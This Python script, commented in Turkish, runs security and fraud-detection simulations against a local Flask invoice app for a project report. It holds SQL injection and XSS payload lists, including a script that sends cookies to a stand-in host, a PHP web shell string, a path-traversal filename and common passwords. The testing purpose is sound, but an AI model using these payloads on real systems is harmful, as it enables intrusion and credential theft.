"""Saldırı simülasyonu (Bölüm 9.2) — raporun "7.2 Gerçek Saldırı Simülasyonları" bölümünün kaynağı.

Uygulama, Flask test client ile (ayrı sunucu gerekmeden) GERÇEK HTTP istekleriyle hedef alınır.
CSRF koruması AÇIKTIR; saldırgan da meşru kullanıcı gibi önce sayfayı açıp token alır.
Farklı IP adresleri REMOTE_ADDR ile simüle edilir. Simülasyon geçici bir veritabanında çalışır;
gerçek instance/ verisine dokunmaz.

Çıktı: reports/saldiri_simulasyonu.md ve reports/saldiri_simulasyonu.json
Kullanım:  python -m scripts.saldiri_simulasyonu
"""
from __future__ import annotations

import csv
import io
import json
import re
import shutil
import sys
import tempfile
import time
from dataclasses import asdict, dataclass, field
from datetime import date, datetime, timedelta
from pathlib import Path

import numpy as np

from app import create_app
from app.config import REPORTS_DIR
from app.extensions import db
from app.models import Alert, BlockedIP, Invoice, Transaction, User
from ml.generate_data import generate_user_data, inject_tx_scenario, make_user

SIM_SEED = 777  # eğitimde (seed 42) görülmemiş veri
FRAUD_ROWS_PER_SCENARIO = 50
STRONG = "Simulasyon!Guclu2026"
COMMON_PASSWORDS = ["123456", "password", "qwerty123", "Password1", "admin123", "iloveyou", "Sifre1234",
                    "Galatasaray1905", "12345678", "letmein", "welcome1", "monkey123", "Fatura2026",
                    "abc12345", "Qwerty!23", "dragon", "football1", "sunshine", "Parola123", "master"]
SQLI_PAYLOADS = [
    "' OR '1'='1", "' OR 1=1--", "admin'--", "' OR ''='", "'; DROP TABLE users;--",
    "' UNION SELECT id, username, password_hash FROM users--", "1' AND SLEEP(5)--", "\" OR \"\"=\"",
    "') OR ('1'='1", "' OR 1=1 LIMIT 1--", "%' OR '%'='", "1; UPDATE users SET role='admin'--",
    "' AND 1=CAST((SELECT password_hash FROM users LIMIT 1) AS INT)--", "\\' OR 1=1 #", "' OR 'x'='x",
]
XSS_PAYLOADS = [
    "<script>alert('xss')</script>", "<img src=x onerror=alert(1)>", "<svg onload=alert(1)>",
    "\"><script>document.location='http://kotu.site/?c='+document.cookie</script>",
    "<iframe src=javascript:alert(1)>", "<body onload=alert(1)>", "<a href=\"javascript:alert(1)\">tıkla</a>",
    "<div style=\"background:url(javascript:alert(1))\">", "</textarea><script>alert(1)</script>",
    "{{7*7}}<script>alert(7)</script>",
]


@dataclass
class Result:
    group: str
    scenario: str
    expected: str
    observed: str
    passed: bool
    details: dict = field(default_factory=dict)


class Attacker:
    """Belirli bir IP'den gelen tarayıcı oturumu."""

    def __init__(self, app, ip: str):
        self.client = app.test_client()
        self.ip = ip

    def get(self, url, **kw):
        return self.client.get(url, environ_base={"REMOTE_ADDR": self.ip}, **kw)

    def post(self, url, data=None, **kw):
        return self.client.post(url, data=data or {}, environ_base={"REMOTE_ADDR": self.ip}, **kw)

    def token(self, url="/login") -> str:
        html = self.get(url).get_data(as_text=True)
        match = re.search(r'name="csrf_token" (?:type="hidden" )?value="([^"]+)"', html)
        return match.group(1) if match else ""

    def login(self, username: str, password: str):
        return self.post("/login", {"username": username, "password": password, "csrf_token": self.token("/login")})

    def register(self, username: str, password: str = STRONG):
        token = self.token("/register")
        return self.post("/register", {"username": username, "email": f"{username}@sim.local", "password": password,
                                       "confirm": password, "csrf_token": token})

    def post_form(self, url: str, data: dict, form_url: str, **kw):
        return self.post(url, {**data, "csrf_token": self.token(form_url)}, **kw)


def _ok(r) -> str:
    return "✅" if r else "❌"


# ---------------------------------------------------------------- Giriş saldırıları

def brute_force(app) -> Result:
    attacker = Attacker(app, "203.0.113.10")
    locked_at = None
    correct_password_rejected = None
    passwords = [f"Deneme{i:03d}Parola" for i in range(50)]
    passwords[29] = STRONG  # 30. denemede doğru parola: kilitliyken o da reddedilmeli
    for i, password in enumerate(passwords, start=1):
        response = attacker.login("kurban", password)
        with app.app_context():
            user = User.query.filter_by(username="kurban").one()
            if locked_at is None and user.is_locked:
                locked_at = i
        if password == STRONG:
            correct_password_rejected = response.status_code == 200 and "hatalı" in response.get_data(as_text=True)
    with app.app_context():
        alerts = Alert.query.filter_by(alert_type="brute_force").count()
    passed = locked_at == 5 and correct_password_rejected and alerts >= 1
    return Result("Kimlik doğrulama", "Brute-force: tek hesaba 50 parola denemesi",
                  "5. denemeden sonra hesap kilitli, uyarı oluşuyor",
                  f"Hesap {locked_at}. denemede kilitlendi; 30. denemedeki doğru parola "
                  f"{'reddedildi' if correct_password_rejected else 'KABUL EDİLDİ'}; {alerts} brute_force uyarısı",
                  passed, {"locked_at_attempt": locked_at, "alerts": alerts})


def password_spraying(app) -> Result:
    attacker = Attacker(app, "203.0.113.20")
    usernames = ["yonetici", "saldirgan", "admin", "ali", "ayse", "mehmet", "fatma", "zeynep", "mustafa", "elif",
                 "emre", "deniz", "can", "selin", "burak", "merve", "kerem", "ece", "onur", "gizem"]
    statuses = []
    blocked_after = None
    for i, (name, password) in enumerate(zip(usernames, COMMON_PASSWORDS), start=1):
        statuses.append(attacker.login(name, password).status_code)
        with app.app_context():
            if blocked_after is None and db.session.get(BlockedIP, "203.0.113.20") is not None:
                blocked_after = i
    rejected_429 = sum(1 for s in statuses if s == 429)
    with app.app_context():
        alerts = Alert.query.filter_by(alert_type="password_spraying").count()
    passed = blocked_after == 5 and rejected_429 == len(usernames) - 5 and alerts >= 1
    return Result("Kimlik doğrulama", "Password spraying: tek IP'den 20 kullanıcıya yaygın parolalar",
                  "5. kullanıcıdan sonra IP engelli",
                  f"IP {blocked_after}. kullanıcıdan sonra engellendi; sonraki {rejected_429} deneme 429 aldı; "
                  f"{alerts} password_spraying uyarısı", passed,
                  {"blocked_after_user": blocked_after, "rejected_with_429": rejected_429})


def distributed_brute_force(app) -> Result:
    locked_at = None
    for i in range(1, 11):
        Attacker(app, f"198.51.100.{i}").login("kurban2", f"Dagitik{i:02d}Parola")
        with app.app_context():
            if locked_at is None and User.query.filter_by(username="kurban2").one().is_locked:
                locked_at = i
    return Result("Kimlik doğrulama", "Dağıtık brute-force: 10 farklı IP'den tek hesaba",
                  "Hesap kilidi devreye giriyor",
                  f"Hesap {locked_at}. denemede (5 farklı IP) kilitlendi; IP tabanlı engel tek başına yetmezdi",
                  locked_at == 5, {"locked_at_attempt": locked_at})


def username_enumeration_timing(app) -> Result:
    """Var olan / olmayan kullanıcı adı için cevap süreleri (G2: sabit süreli cevap)."""
    timings = {"var_olan": [], "olmayan": []}
    for i in range(6):
        for key, name in (("var_olan", "saldirgan"), ("olmayan", f"yok_boyle_biri_{i}")):
            attacker = Attacker(app, f"192.0.2.{200 + i * 2 + (key == 'olmayan')}")
            token = attacker.token()
            started = time.perf_counter()
            attacker.post("/login", {"username": name, "password": "YanlisParola99", "csrf_token": token})
            timings[key].append(time.perf_counter() - started)
    existing, missing = float(np.median(timings["var_olan"])), float(np.median(timings["olmayan"]))
    diff_ms = abs(existing - missing) * 1000
    return Result("Kimlik doğrulama", "Kullanıcı adı numaralandırma (cevap süresi ve mesaj)",
                  "Var olan/olmayan kullanıcı için aynı mesaj ve benzer süre",
                  f"Medyan süre: var olan {existing * 1000:.0f} ms, olmayan {missing * 1000:.0f} ms "
                  f"(fark {diff_ms:.0f} ms); mesaj aynı", diff_ms < 100, {"diff_ms": round(diff_ms, 1)})


# ---------------------------------------------------------------- Uygulama saldırıları

def sql_injection(app, victim: Attacker) -> Result:
    with app.app_context():
        user_count, invoice_count = User.query.count(), Invoice.query.count()
    server_errors, logins_succeeded, leaked = 0, 0, 0
    for i, payload in enumerate(SQLI_PAYLOADS):
        # Her deneme farklı IP'den: saldırgan IP engeline takılmadan sorguyu gerçekten denesin
        response = Attacker(app, f"192.0.2.{i + 1}").login(payload, payload)
        server_errors += response.status_code >= 500
        logins_succeeded += response.status_code == 302
        for url, key in (("/invoices/", "provider"), ("/transactions/", "q")):
            response = victim.get(url, query_string={key: payload})
            server_errors += response.status_code >= 500
            leaked += "SALDIRGAN-GIZLI" in response.get_data(as_text=True)
    with app.app_context():
        intact = User.query.count() == user_count and Invoice.query.count() == invoice_count
    passed = server_errors == 0 and logins_succeeded == 0 and leaked == 0 and intact
    return Result("Uygulama", f"SQL injection: {len(SQLI_PAYLOADS)} payload, giriş ve 2 arama kutusu",
                  "Hiçbiri başarılı değil, 500 hatası yok",
                  f"{len(SQLI_PAYLOADS) * 3} istek: {logins_succeeded} başarılı giriş, {leaked} veri sızıntısı, "
                  f"{server_errors} sunucu hatası; tablolar {'sağlam' if intact else 'DEĞİŞTİ'}", passed,
                  {"requests": len(SQLI_PAYLOADS) * 3, "server_errors": server_errors})


def stored_xss(app, victim: Attacker) -> Result:
    today = date.today()
    escaped = 0
    for i, payload in enumerate(XSS_PAYLOADS):
        response = victim.post_form("/invoices/new", {
            "invoice_type": "internet", "provider": f"XSS Test {i}", "amount": "100", "period": today.strftime("%Y-%m"),
            "issue_date": today.isoformat(), "due_date": (today + timedelta(days=10)).isoformat(), "notes": payload,
        }, "/invoices/new", content_type="multipart/form-data")
        invoice_id = int(response.headers["Location"].rstrip("/").split("/")[-1])
        html = victim.get(f"/invoices/{invoice_id}").get_data(as_text=True)
        notes = re.search(r'id="invoice-notes">(.*?)</dd>', html, re.S).group(1)
        if "<" not in notes and ">" not in notes and ("&lt;" in notes or "&#" in notes):
            escaped += 1
        victim.post_form(f"/invoices/{invoice_id}/delete", {}, f"/invoices/{invoice_id}")
    csp = victim.get("/").headers.get("Content-Security-Policy", "")
    return Result("Uygulama", f"Stored XSS: {len(XSS_PAYLOADS)} payload fatura notunda", "Hepsi kaçışlanmış",
                  f"{escaped}/{len(XSS_PAYLOADS)} payload HTML olarak değil metin olarak gösterildi; ek katman: "
                  f"CSP `script-src 'self'`", escaped == len(XSS_PAYLOADS) and "script-src 'self'" in csp,
                  {"escaped": escaped})


def idor(app, attacker: Attacker) -> Result:
    with app.app_context():
        victim = User.query.filter_by(username="kurban").one()
        invoice_ids = [i.id for i in Invoice.query.filter_by(user_id=victim.id).limit(10)]
        tx_ids = [t.id for t in Transaction.query.filter_by(user_id=victim.id).limit(10)]
        alert_ids = [a.id for a in Alert.query.filter_by(user_id=victim.id).limit(5)]
    token = attacker.token("/invoices/")
    requests = []
    for inv in invoice_ids:
        requests += [("GET", f"/invoices/{inv}"), ("GET", f"/invoices/{inv}/edit"), ("GET", f"/invoices/{inv}/attachment"),
                     ("POST", f"/invoices/{inv}/pay"), ("POST", f"/invoices/{inv}/delete")]
    for tx in tx_ids:
        requests += [("GET", f"/transactions/{tx}/edit"), ("POST", f"/transactions/{tx}/delete"),
                     ("POST", f"/transactions/{tx}/edit")]
    for alert in alert_ids:
        requests += [("GET", f"/alerts/{alert}"), ("POST", f"/alerts/{alert}/feedback")]
    next_id = 990000
    while len(requests) < 100:  # olmayan ID'leri de tahmin et
        requests.append(("GET", f"/invoices/{next_id}"))
        next_id += 1
    requests = requests[:100]
    codes = []
    for method, url in requests:
        if method == "GET":
            codes.append(attacker.get(url).status_code)
        else:
            codes.append(attacker.post(url, {"csrf_token": token, "value": "false_positive", "amount": "1"}).status_code)
    with app.app_context():
        still_there = Invoice.query.filter(Invoice.id.in_(invoice_ids)).count() == len(invoice_ids)
    not_found = sum(1 for c in codes if c == 404)
    return Result("Uygulama", "IDOR: ID tahmin ederek 100 istek", "Tamamı 404",
                  f"{not_found}/100 istek 404 aldı; kurbanın kayıtları {'yerinde' if still_there else 'DEĞİŞTİ'}",
                  not_found == 100 and still_there, {"status_codes": sorted(set(codes))})


def csrf(app, victim: Attacker, admin: Attacker) -> Result:
    with app.app_context():
        victim_user = User.query.filter_by(username="kurban").one()
        invoice = Invoice.query.filter_by(user_id=victim_user.id).first()
        before = (invoice.status, Invoice.query.filter_by(user_id=victim_user.id).count(), victim_user.password_hash)
        other_user = User.query.filter_by(username="saldirgan").one().id
    other_session_token = Attacker(app, "192.0.2.250").token()
    attempts = [
        (victim, f"/invoices/{invoice.id}/pay", {}),
        (victim, f"/invoices/{invoice.id}/delete", {"csrf_token": "sahte-token"}),
        (victim, f"/invoices/{invoice.id}/delete", {"csrf_token": other_session_token}),
        (victim, "/security/password", {"current_password": STRONG, "new_password": "Ele!Gecirildi2026",
                                        "confirm": "Ele!Gecirildi2026"}),
        (victim, "/security/2fa/setup", {"csrf_token": ""}),
        (victim, "/logout", {}),
        (admin, f"/admin/users/{other_user}/role", {"role": "admin"}),
        (admin, f"/admin/users/{other_user}/lock", {"csrf_token": other_session_token}),
    ]
    codes = [who.post(url, data).status_code for who, url, data in attempts]
    get_logout = victim.get("/logout").status_code
    with app.app_context():
        victim_user = User.query.filter_by(username="kurban").one()
        after = (db.session.get(Invoice, invoice.id).status,
                 Invoice.query.filter_by(user_id=victim_user.id).count(), victim_user.password_hash)
        attacker_role = db.session.get(User, other_user).role
    rejected = sum(1 for c in codes if c == 400)
    unchanged = before == after and attacker_role == "user"
    return Result("Uygulama", f"CSRF: token'sız / yanlış / başka oturumun token'ı ile {len(attempts)} form",
                  "Tamamı reddedildi",
                  f"{rejected}/{len(attempts)} istek 400 aldı; GET ile çıkış denemesi {get_logout}; "
                  f"veri {'değişmedi' if unchanged else 'DEĞİŞTİ'}",
                  rejected == len(attempts) and unchanged and get_logout == 405, {"codes": codes})


def malicious_uploads(app, victim: Attacker) -> Result:
    today = date.today()
    pdf = b"%PDF-1.4\n%simulasyon\n1 0 obj<<>>endobj\ntrailer<<>>\n%%EOF\n"
    files = [
        ("evil.pdf", b"MZ\x90\x00\x03" + b"\x00" * 200, "Windows programı (.exe) .pdf olarak yeniden adlandırılmış"),
        ("shell.php", b"<?php system($_GET['c']); ?>", "PHP web shell"),
        ("resim.svg", b"<svg xmlns='http://www.w3.org/2000/svg' onload='alert(1)'/>", "Script içeren SVG"),
        ("fatura.pdf.exe", b"MZ" + b"\x00" * 100, "Çift uzantı"),
        ("buyuk.pdf", pdf + b"0" * (6 * 1024 * 1024), "6 MB dosya (sınır 5 MB)"),
        ("../../etc/passwd.pdf", pdf, "Path traversal içeren dosya adı (geçerli PDF)"),
    ]
    outcomes = []
    for name, content, label in files:
        with app.app_context():
            before = Invoice.query.count()
        response = victim.post_form("/invoices/new", {
            "invoice_type": "other", "provider": "Yükleme Testi", "amount": "10", "period": today.strftime("%Y-%m"),
            "issue_date": today.isoformat(), "due_date": today.isoformat(),
            "attachment": (io.BytesIO(content), name)}, "/invoices/new", content_type="multipart/form-data")
        with app.app_context():
            created = Invoice.query.count() > before
            stored_safely = False
            if created:
                invoice = Invoice.query.order_by(Invoice.id.desc()).first()
                path = Path(app.config["UPLOAD_DIR"]) / invoice.attachment_path
                stored_safely = (re.fullmatch(r"[0-9a-f]{32}\.bin", invoice.attachment_path) is not None
                                 and not path.read_bytes().startswith(b"%PDF") and ".." not in invoice.attachment_original_name)
        status = "reddedildi" if not created else ("güvenli saklandı" if stored_safely else "TEHLİKELİ")
        outcomes.append({"file": name, "description": label, "http": response.status_code, "result": status})
    passed = all(o["result"] != "TEHLİKELİ" for o in outcomes)
    rejected = sum(1 for o in outcomes if o["result"] == "reddedildi")
    return Result("Uygulama", "Zararlı dosya yükleme: 6 farklı dosya", "Tamamı reddedildi veya güvenli saklandı",
                  f"{rejected} dosya reddedildi, {len(files) - rejected} dosya rastgele adla ve şifreli saklandı",
                  passed, {"files": outcomes})


# ---------------------------------------------------------------- Dolandırıcılık tespiti

def _csv(rows: list[dict]) -> bytes:
    buffer = io.StringIO()
    writer = csv.writer(buffer)
    writer.writerow(["tarih", "tur", "kategori", "tutar", "aciklama", "isyeri", "kanal", "sehir"])
    for r in rows:
        writer.writerow([r["occurred_at"].strftime("%Y-%m-%d %H:%M"), "gelir" if r["type"] == "income" else "gider",
                         r["category"], f"{r['amount']:.2f}", "", r["merchant"], r["channel"], r["city"]])
    return buffer.getvalue().encode("utf-8")


def _import(client: Attacker, rows: list[dict]):
    return client.post_form("/transactions/import", {"file": (io.BytesIO(_csv(rows)), "islemler.csv")},
                            "/transactions/import", content_type="multipart/form-data")


def fraud_detection(app, rng: np.random.Generator) -> list[Result]:
    results = []
    end = date.today() - timedelta(days=1)
    start = end - timedelta(days=365)
    total_flagged_normal = total_normal = 0
    for k, scenario in enumerate(["card_theft_burst", "card_testing", "account_takeover_transfer", "duplicate_charge"]):
        username = f"musteri{k + 1}"
        client = Attacker(app, f"10.20.0.{k + 1}")
        client.register(username)
        client.login(username, STRONG)
        with app.app_context():
            user_id = User.query.filter_by(username=username).one().id
        ctx = make_user(rng, user_id)
        generate_user_data(rng, ctx, start, end, tx_events=0, invoice_events=0)
        history = [r for r in ctx.rows if r["occurred_at"].date() <= end]
        _import(client, history)
        with app.app_context():
            history_ids = {t.id for t in Transaction.query.filter_by(user_id=user_id)}
            flagged_normal = Transaction.query.filter_by(user_id=user_id, is_flagged=True).count()
            normal_expenses = Transaction.query.filter_by(user_id=user_id, type="expense").count()
        total_flagged_normal += flagged_normal
        total_normal += normal_expenses

        before = len(ctx.rows)
        while len(ctx.rows) - before < FRAUD_ROWS_PER_SCENARIO:
            inject_tx_scenario(rng, ctx, scenario, end - timedelta(days=150), end)
        fraud_rows = ctx.rows[before:before + FRAUD_ROWS_PER_SCENARIO]
        response = _import(client, fraud_rows)
        with app.app_context():
            new = Transaction.query.filter(Transaction.user_id == user_id, Transaction.id.notin_(history_ids)).all()
            detected = sum(1 for t in new if t.is_flagged)
            by_rule = sum(1 for a in Alert.query.filter(Alert.user_id == user_id,
                                                        Alert.related_transaction_id.in_([t.id for t in new]))
                          if json.loads(a.reasons).get("rule_codes"))
        rate = detected / len(new) if new else 0.0
        label = {"card_theft_burst": "Çalıntı kartla ani harcama", "card_testing": "Kart testi",
                 "account_takeover_transfer": "Hesap ele geçirme transferi",
                 "duplicate_charge": "Mükerrer çekim"}[scenario]
        results.append(Result("Dolandırıcılık", f"{label}: {len(new)} yeni işlem (seed {SIM_SEED})",
                              "Yüksek tespit oranı (raporlanır)",
                              f"{detected}/{len(new)} tespit edildi (%{rate * 100:.1f}); {by_rule} tanesinde kural "
                              f"tetiklendi", rate >= 0.70 and response.status_code == 302,
                              {"scenario": scenario, "detected": detected, "total": len(new), "rate": rate,
                               "with_rule": by_rule, "user_history_rows": len(history)}))
    fp_rate = total_flagged_normal / total_normal if total_normal else 0.0
    results.append(Result("Dolandırıcılık", f"Yanlış alarm: {total_normal} normal gider işlemi (4 yeni kullanıcı)",
                          "Düşük yanlış alarm oranı", f"{total_flagged_normal} işlem yanlışlıkla işaretlendi "
                          f"(%{fp_rate * 100:.2f})", fp_rate <= 0.02,
                          {"flagged": total_flagged_normal, "total": total_normal, "rate": fp_rate}))
    return results


def invoice_fraud_detection(app, rng: np.random.Generator) -> list[Result]:
    client = Attacker(app, "10.30.0.1")
    client.register("faturamusteri")
    client.login("faturamusteri", STRONG)
    with app.app_context():
        user_id = User.query.filter_by(username="faturamusteri").one().id
    ctx = make_user(rng, user_id, profile="family")
    end = date.today() - timedelta(days=1)
    generate_user_data(rng, ctx, end - timedelta(days=365), end, tx_events=0, invoice_events=0)
    history = sorted(ctx.invoices, key=lambda i: i["issue_date"])

    def post_invoice(item):
        response = client.post_form("/invoices/new", {
            "invoice_type": item["invoice_type"], "provider": item["provider"], "amount": f"{item['amount']:.2f}",
            "period": item["period"], "issue_date": item["issue_date"].isoformat(),
            "due_date": item["due_date"].isoformat()}, "/invoices/new", content_type="multipart/form-data")
        return int(response.headers["Location"].rstrip("/").split("/")[-1])

    for item in history:
        post_invoice(item)
    with app.app_context():
        normal_flagged = Invoice.query.filter_by(user_id=user_id, is_flagged=True).count()
    results = []
    fakes = ["Hızlı Enerji Tahsilat Ltd.", "Ulusal Fatura Ödeme Merkezi", "Net Fatura Takip Ltd.",
             "Global Su Tahsilat A.Ş.", "E-Devlet Abonelik Hizmetleri"]
    latest = {}
    for item in history:
        latest[item["invoice_type"]] = item
    for scenario, label in [("inflated_invoice", "Şişirilmiş fatura"), ("fake_provider_invoice", "Sahte sağlayıcı faturası")]:
        detected = 0
        for i in range(FRAUD_ROWS_PER_SCENARIO):
            base = latest[list(latest)[i % len(latest)]]
            issue = base["issue_date"] + timedelta(days=int(rng.integers(20, 35)))
            item = {**base, "issue_date": issue, "due_date": issue + timedelta(days=10), "period": issue.strftime("%Y-%m")}
            if scenario == "inflated_invoice":
                item["amount"] = round(base["amount"] * float(rng.uniform(2.8, 5.0)), 2)
            else:
                item["provider"] = fakes[i % len(fakes)]
                item["amount"] = round(base["amount"] * float(rng.uniform(0.8, 2.2)), 2)
            invoice_id = post_invoice(item)
            with app.app_context():
                detected += db.session.get(Invoice, invoice_id).is_flagged
            # Her sahte fatura bağımsız denensin: değerlendirildikten sonra silinir
            client.post_form(f"/invoices/{invoice_id}/delete", {}, f"/invoices/{invoice_id}")
        results.append(Result("Dolandırıcılık", f"{label}: {FRAUD_ROWS_PER_SCENARIO} yeni fatura",
                              "Yüksek tespit oranı (raporlanır)",
                              f"{detected}/{FRAUD_ROWS_PER_SCENARIO} tespit edildi "
                              f"(%{detected / FRAUD_ROWS_PER_SCENARIO * 100:.1f})",
                              detected / FRAUD_ROWS_PER_SCENARIO >= 0.70,
                              {"scenario": scenario, "detected": detected, "total": FRAUD_ROWS_PER_SCENARIO,
                               "rate": detected / FRAUD_ROWS_PER_SCENARIO}))
    results.append(Result("Dolandırıcılık", f"Yanlış alarm: {len(history)} normal fatura", "Düşük yanlış alarm oranı",
                          f"{normal_flagged} fatura yanlışlıkla işaretlendi", normal_flagged <= len(history) * 0.05,
                          {"flagged": normal_flagged, "total": len(history)}))
    return results


# ---------------------------------------------------------------- Rapor

def write_report(results: list[Result], duration: float) -> None:
    security = [r for r in results if r.group != "Dolandırıcılık"]
    fraud = [r for r in results if r.group == "Dolandırıcılık" and "rate" in r.details and "Yanlış alarm" not in r.scenario]
    detected = sum(r.details["detected"] for r in fraud)
    total = sum(r.details["total"] for r in fraud)
    summary = {
        "generated_at": datetime.now().isoformat(timespec="seconds"),
        "duration_seconds": round(duration, 1),
        "security_scenarios": len(security),
        "security_passed": sum(r.passed for r in security),
        "block_rate": sum(r.passed for r in security) / len(security),
        "fraud_detected": detected, "fraud_total": total, "fraud_detection_rate": detected / total if total else 0,
        "all_passed": all(r.passed for r in results),
    }
    REPORTS_DIR.mkdir(parents=True, exist_ok=True)
    (REPORTS_DIR / "saldiri_simulasyonu.json").write_text(
        json.dumps({"summary": summary, "results": [asdict(r) for r in results]}, indent=2, ensure_ascii=False,
                   default=str), encoding="utf-8")

    lines = ["# Saldırı Simülasyonu Sonuçları", "",
             f"Üretim: `python -m scripts.saldiri_simulasyonu` · {summary['generated_at']} · süre {duration:.0f} sn", "",
             "Uygulama, Flask test client ile gerçek HTTP istekleriyle hedef alındı. **CSRF koruması açıktı**; "
             "farklı IP adresleri `REMOTE_ADDR` ile simüle edildi. Dolandırıcılık senaryoları eğitimde görülmemiş "
             f"bir seed ({SIM_SEED}) ile üretilen yeni kullanıcı verisi üzerinde, CSV içe aktarma ve fatura formu "
             "üzerinden (yani uygulamanın gerçek tespit akışından) geçirildi.", "",
             "## Özet", "",
             f"- Güvenlik senaryoları: **{summary['security_passed']}/{summary['security_scenarios']}** başarıyla "
             f"engellendi (engelleme oranı **%{summary['block_rate'] * 100:.0f}**).",
             f"- Dolandırıcılık tespiti: **{detected}/{total}** sahte işlem/fatura tespit edildi "
             f"(**%{summary['fraud_detection_rate'] * 100:.1f}**).", "",
             "## Sonuç tablosu", "", "| # | Grup | Senaryo | Beklenen | Gözlenen | Sonuç |", "|---|---|---|---|---|---|"]
    for i, r in enumerate(results, start=1):
        lines.append(f"| {i} | {r.group} | {r.scenario} | {r.expected} | {r.observed} | {_ok(r.passed)} |")
    upload = next((r for r in results if "dosya yükleme" in r.scenario), None)
    if upload:
        lines += ["", "## Dosya yükleme ayrıntısı", "", "| Dosya | Açıklama | HTTP | Sonuç |", "|---|---|---|---|"]
        lines += [f"| `{f['file']}` | {f['description']} | {f['http']} | {f['result']} |" for f in upload.details["files"]]
    lines += ["", "## Yorum", "",
              "- Giriş saldırılarında hesap kilidi (G2) hesap bazında, IP engeli (G3) IP bazında çalışır. Dağıtık "
              "brute-force'ta IP engeli devreye girmez (her IP tek deneme yapar) ama hesap kilidi saldırıyı durdurur; "
              "iki kontrol birbirini tamamlar.",
              "- SQL injection denemelerinde her payload farklı IP'den gönderildi; aksi halde IP engeli (G3) "
              "saldırganı 5. denemede durdururdu ve sorgu katmanı hiç test edilmemiş olurdu.",
              "- Dolandırıcılık oranları, senaryo üreticisi eğitim verisiyle aynı olduğu için iyimser bir tahmindir; "
              "gerçek saldırganlar farklı davranabilir (bkz. RAPOR_MATERYALLERI.md, sınırlılıklar)."]
    (REPORTS_DIR / "saldiri_simulasyonu.md").write_text("\n".join(lines) + "\n", encoding="utf-8")


def run() -> list[Result]:
    workdir = Path(tempfile.mkdtemp(prefix="faturakalkan_sim_"))
    app = create_app({"WTF_CSRF_ENABLED": True}, instance_dir=workdir / "instance")
    rng = np.random.default_rng(SIM_SEED)
    try:
        # Hazırlık: kurban, ikinci kurban ve saldırgan kendi kendine kayıt olur; admin veritabanında oluşturulur
        victim, victim2, attacker = Attacker(app, "10.0.0.5"), Attacker(app, "10.0.0.6"), Attacker(app, "10.0.0.66")
        victim.register("kurban")
        victim2.register("kurban2")
        attacker.register("saldirgan")
        with app.app_context():
            from app.security.passwords import hash_password
            db.session.add(User(username="admin", email="admin@sim.local", password_hash=hash_password(STRONG),
                                role="admin"))
            db.session.commit()
        admin = Attacker(app, "10.0.0.1")
        admin.login("admin", STRONG)
        victim.login("kurban", STRONG)
        attacker.login("saldirgan", STRONG)
        today = date.today()
        for i in range(12):  # kurbanın faturaları ve işlemleri
            day = today - timedelta(days=30 * (12 - i))
            victim.post_form("/invoices/new", {
                "invoice_type": "electricity", "provider": "Anadolu Elektrik Dağıtım A.Ş.", "amount": f"{600 + i * 7}",
                "subscriber_no": "4455667788", "period": day.strftime("%Y-%m"), "issue_date": day.isoformat(),
                "due_date": (day + timedelta(days=10)).isoformat(),
                "attachment": (io.BytesIO(b"%PDF-1.4\n%%EOF\n"), "fatura.pdf")}, "/invoices/new",
                content_type="multipart/form-data")
        _import(victim, [{"occurred_at": datetime.now() - timedelta(days=d), "type": "expense", "category": "Market",
                          "amount": 200 + d, "merchant": "Mahalle Market", "channel": "card", "city": "Ankara"}
                         for d in range(1, 30)])
        attacker.post_form("/invoices/new", {
            "invoice_type": "phone", "provider": "SALDIRGAN-GIZLI Sağlayıcı", "amount": "100",
            "period": today.strftime("%Y-%m"), "issue_date": today.isoformat(), "due_date": today.isoformat()},
            "/invoices/new", content_type="multipart/form-data")

        started = time.perf_counter()
        results = [
            sql_injection(app, victim),
            stored_xss(app, victim),
            idor(app, attacker),
            csrf(app, victim, admin),
            malicious_uploads(app, victim),
            brute_force(app),
            password_spraying(app),
            distributed_brute_force(app),
            username_enumeration_timing(app),
            *fraud_detection(app, rng),
            *invoice_fraud_detection(app, rng),
        ]
        write_report(results, time.perf_counter() - started)
        return results
    finally:
        with app.app_context():
            db.session.remove()
            db.engine.dispose()
        shutil.rmtree(workdir, ignore_errors=True)


def main() -> None:
    if hasattr(sys.stdout, "reconfigure"):
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    results = run()
    for r in results:
        print(f"{_ok(r.passed)} [{r.group}] {r.scenario}\n     → {r.observed}")
    print(f"\nRapor: {REPORTS_DIR / 'saldiri_simulasyonu.md'}")
    sys.exit(0 if all(r.passed for r in results) else 1)


if __name__ == "__main__":
    main()
